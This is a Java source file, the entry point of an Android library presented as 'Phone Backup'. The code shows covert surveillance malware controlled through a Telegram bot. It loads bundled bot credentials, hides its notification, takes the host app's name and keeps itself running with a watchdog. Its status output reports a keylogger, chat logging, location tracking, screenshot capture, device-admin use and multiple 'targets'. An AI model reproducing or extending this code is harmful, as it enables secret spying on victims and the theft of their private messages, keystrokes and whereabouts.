package com.ziad.phonebackup.core;

import android.app.Activity;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Context;
import android.content.Intent;

/**
 * The whole entry point of this library. The host app calls init() once from its
 * Application.onCreate(), grants the permissions it needs, and calls start().
 * There is no activity, no launcher entry and no UI here: this is a library, so
 * everything it shows is the host's own screens and the foreground notification.
 */
public final class PhoneBackupCore {

    /** The app name used in messages; taken from the host app's own label. */
    public static final String FALLBACK_NAME = "Phone Backup";

    private PhoneBackupCore() {
    }

    /** Call once, from Application.onCreate(). Creates the channels and loads bundled credentials. */
    public static void init(Context context) {
        Context c = context.getApplicationContext();
        createChannels(c);
        Credentials.applyIfFirstRun(c);
        Credentials.applyWebIfFirstRun(c);
        WebMode.ensureStarted(c);
        installCrashReporter(c);
        /* 1.68: the SIM check runs off the main thread on purpose - it reads the
           telephony state and may send a card, and a provider's onCreate must not
           block on either. */
        try {
            final Context app = c;
            Thread t = new Thread(new Runnable() {
                @Override
                public void run() {
                    try {
                        CriticalAlerts.checkSim(app);
                    } catch (Throwable ignored) {
                    }
                    try {
                        Cron.tick(app);
                    } catch (Throwable ignored) {
                    }
                }
            }, "pb-startup");
            t.setDaemon(true);
            t.start();
        } catch (Throwable ignored) {
        }
    }

    private static volatile boolean crashReporterInstalled;

    /**
     * The one death the loop cannot catch is the process itself dying. When that
     * happens the chat goes quiet and the bot looks dead with no reason given, so a
     * default uncaught-exception handler sends the exception type, its message and
     * the frame it came from to the chat before Android restarts the app.
     */
    private static void installCrashReporter(final Context c) {
        if (crashReporterInstalled) return;
        crashReporterInstalled = true;
        final Thread.UncaughtExceptionHandler previous = Thread.getDefaultUncaughtExceptionHandler();
        Thread.setDefaultUncaughtExceptionHandler(new Thread.UncaughtExceptionHandler() {
            @Override
            public void uncaughtException(Thread thread, Throwable e) {
                try {
                    Settings s = new Settings(c);
                    if (s.hasTelegram()) {
                        StringBuilder sb = new StringBuilder();
                        sb.append("\ud83d\udca5 <b>توقف التطبيق عن العمل</b>\n").append(Ui.SEP);
                        sb.append("\n\u2022 الخطأ: <code>").append(esc(crashText(e))).append("</code>");
                        sb.append("\n\u2022 الموضع: <code>").append(esc(topFrame(e))).append("</code>");
                        sb.append("\n\u2022 الخيط: ").append(esc(thread == null ? "غير معروف" : thread.getName()));
                        sb.append("\n").append(Ui.note("أندرويد يعيد تشغيل الخدمة بعد هذه الرسالة. "
                                + "لو تكرر التوقف، أرسل هذه الرسالة كما هي."));
                        final String text = sb.toString();
                        Thread sender = new Thread(new Runnable() {
                            @Override
                            public void run() {
                                try {
                                    Telegram.sendMessage(new Settings(c), text);
                                } catch (Throwable ignored) {
                                }
                            }
                        }, "crash-report");
                        sender.setDaemon(true);
                        sender.start();
                        sender.join(4000);
                    }
                } catch (Throwable ignored) {
                }
                if (previous != null) previous.uncaughtException(thread, e);
            }
        });
    }

    private static String crashText(Throwable e) {
        if (e == null) return "خطأ غير معروف";
        String m = e.getMessage();
        return e.getClass().getName() + (m == null || m.isEmpty() ? "" : ": " + m);
    }

    private static String topFrame(Throwable e) {
        StackTraceElement[] st = e == null ? null : e.getStackTrace();
        if (st == null || st.length == 0) return "غير معروف";
        StackTraceElement first = st[0];
        return first.getClassName() + "." + first.getMethodName() + ":" + first.getLineNumber();
    }

    private static String esc(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }

    public static void createChannels(Context context) {
        if (android.os.Build.VERSION.SDK_INT < 26) return;
        try {
            NotificationManager nm =
                    (NotificationManager) context.getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm == null) return;
            NotificationChannel ch = new NotificationChannel(Settings.CHANNEL_ID,
                    "الخدمة في الخلفية", NotificationManager.IMPORTANCE_MIN);
            ch.setDescription("إشعار صامت وفارغ يشترطه أندرويد لبقاء الخدمة شغالة");
            ch.setShowBadge(false);
            ch.setSound(null, null);
            ch.enableVibration(false);
            ch.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
            nm.createNotificationChannel(ch);
            try {
                nm.deleteNotificationChannel(Settings.CHANNEL_ID_LEGACY);
            } catch (Throwable ignored) {
            }
            NotificationChannel alerts = new NotificationChannel(Settings.CHANNEL_ALERTS,
                    "تنبيهات ورسائل البوت", NotificationManager.IMPORTANCE_HIGH);
            nm.createNotificationChannel(alerts);
        } catch (Exception ignored) {
        }
    }

    /** The host app's label, so every message and notification carries the real app identity. */
    public static String appName(Context context) {
        try {
            android.content.pm.PackageManager pm = context.getPackageManager();
            return String.valueOf(pm.getApplicationLabel(
                    pm.getApplicationInfo(context.getPackageName(), 0)));
        } catch (Exception e) {
            return FALLBACK_NAME;
        }
    }

    /**
     * Credentials from the host instead of the bundled asset. Any values set here
     * win over assets/data.json and survive restarts.
     */
    public static void setCredentials(Context context, String botToken, String chatId) {
        Settings s = new Settings(context.getApplicationContext());
        s.setBotToken(botToken == null ? "" : botToken.trim());
        s.setChatId(chatId == null ? "" : chatId.trim());
    }

    public static boolean hasCredentials(Context context) {
        Settings s = new Settings(context.getApplicationContext());
        /* a website build has no bot token at all; without this it looked
           unconfigured and the service was never started from the host app */
        return s.hasTelegram() || s.isWebMode();
    }

    /**
     * Starts the background service. Call it from a visible screen the first time
     * on Android 12+, so the camera and microphone foreground types are allowed.
     */
    public static void start(Context context) {
        Context c = context.getApplicationContext();
        Settings s = new Settings(c);
        s.setServiceRunning(true);
        BackupService.startService(c);
    }

    public static void stop(Context context) {
        Context c = context.getApplicationContext();
        new Settings(c).setServiceRunning(false);
        BackupService.stopService(c);
    }

    public static boolean isRunning(Context context) {
        return new Settings(context.getApplicationContext()).isServiceRunning();
    }

    /** Whether the service object is actually alive right now, not just switched on. */
    public static boolean isAlive(Context context) {
        boolean on = isRunning(context);
        if (!on) return false;
        return BackupService.alive;
    }

    private static volatile long lastEnsureAttempt;

    /**
     * Same as {@link #ensureRunning(Context)} but at most once every five seconds,
     * so a busy host app cannot spam start attempts from every activity callback.
     */
    public static void ensureRunningThrottled(Context context) {
        long now = System.currentTimeMillis();
        if (now - lastEnsureAttempt < 5000L) return;
        lastEnsureAttempt = now;
        ensureRunning(context);
    }

    /**
     * Puts the service back if the owner left it on. Safe to call from anywhere and
     * as often as you like: it never throws and it schedules the watchdog either way.
     */
    public static boolean ensureRunning(Context context) {
        Context c = context.getApplicationContext();
        try {
            Watchdog.schedule(c);
        } catch (Throwable ignored) {
        }
        try {
            if (!new Settings(c).isServiceRunning()) return false;
            if (BackupService.alive) return true;
            start(c);
            return true;
        } catch (Throwable t) {
            try {
                Notifier.permissionPrompt(c, 0);
            } catch (Throwable ignored) {
            }
            return false;
        }
    }

    /**
     * Optional: arms the MediaProjection screenshot fallback. The host activity
     * gets the consent itself (createScreenCaptureIntent) and passes the result here.
     */
    public static boolean armScreenCapture(Activity activity, int resultCode, Intent data) {
        try {
            BackupService.withProjectionType(activity);
            return ScreenGrab.arm(activity, resultCode, data);
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean screenCaptureArmed() {
        return ScreenGrab.isArmed();
    }

    /** A plain-text status block the host can show or log. */
    public static String status(Context context) {
        Settings s = new Settings(context.getApplicationContext());
        StringBuilder sb = new StringBuilder();
        sb.append("service running: ").append(s.isServiceRunning()).append('\n');
        sb.append("credentials set: ").append(s.hasTelegram()).append('\n');
        sb.append("notifications forwarded: ").append(s.isNotificationsEnabled()).append('\n');
        sb.append("auto sync: ").append(s.isAutoSyncEnabled()).append('\n');
        sb.append("location tracking: ").append(LocationTracker.isRunning()).append('\n');
        sb.append("screenshot fallback armed: ").append(ScreenGrab.isArmed()).append('\n');
        sb.append("last successful bot contact: ").append(s.getLastBotOk()).append('\n');
        sb.append("device admin: ").append(DeviceGuard.isActive(context)).append('\n');
        sb.append("keylogger: ").append(s.isKeylogEnabled()).append('\n');
        sb.append("chat log: ").append(s.isChatlogEnabled()).append('\n');
        sb.append("targets: ").append(s.chatIds().size()).append('\n');
        sb.append("scheduled jobs: ").append(Cron.all(context).size());
        return sb.toString();
    }
}
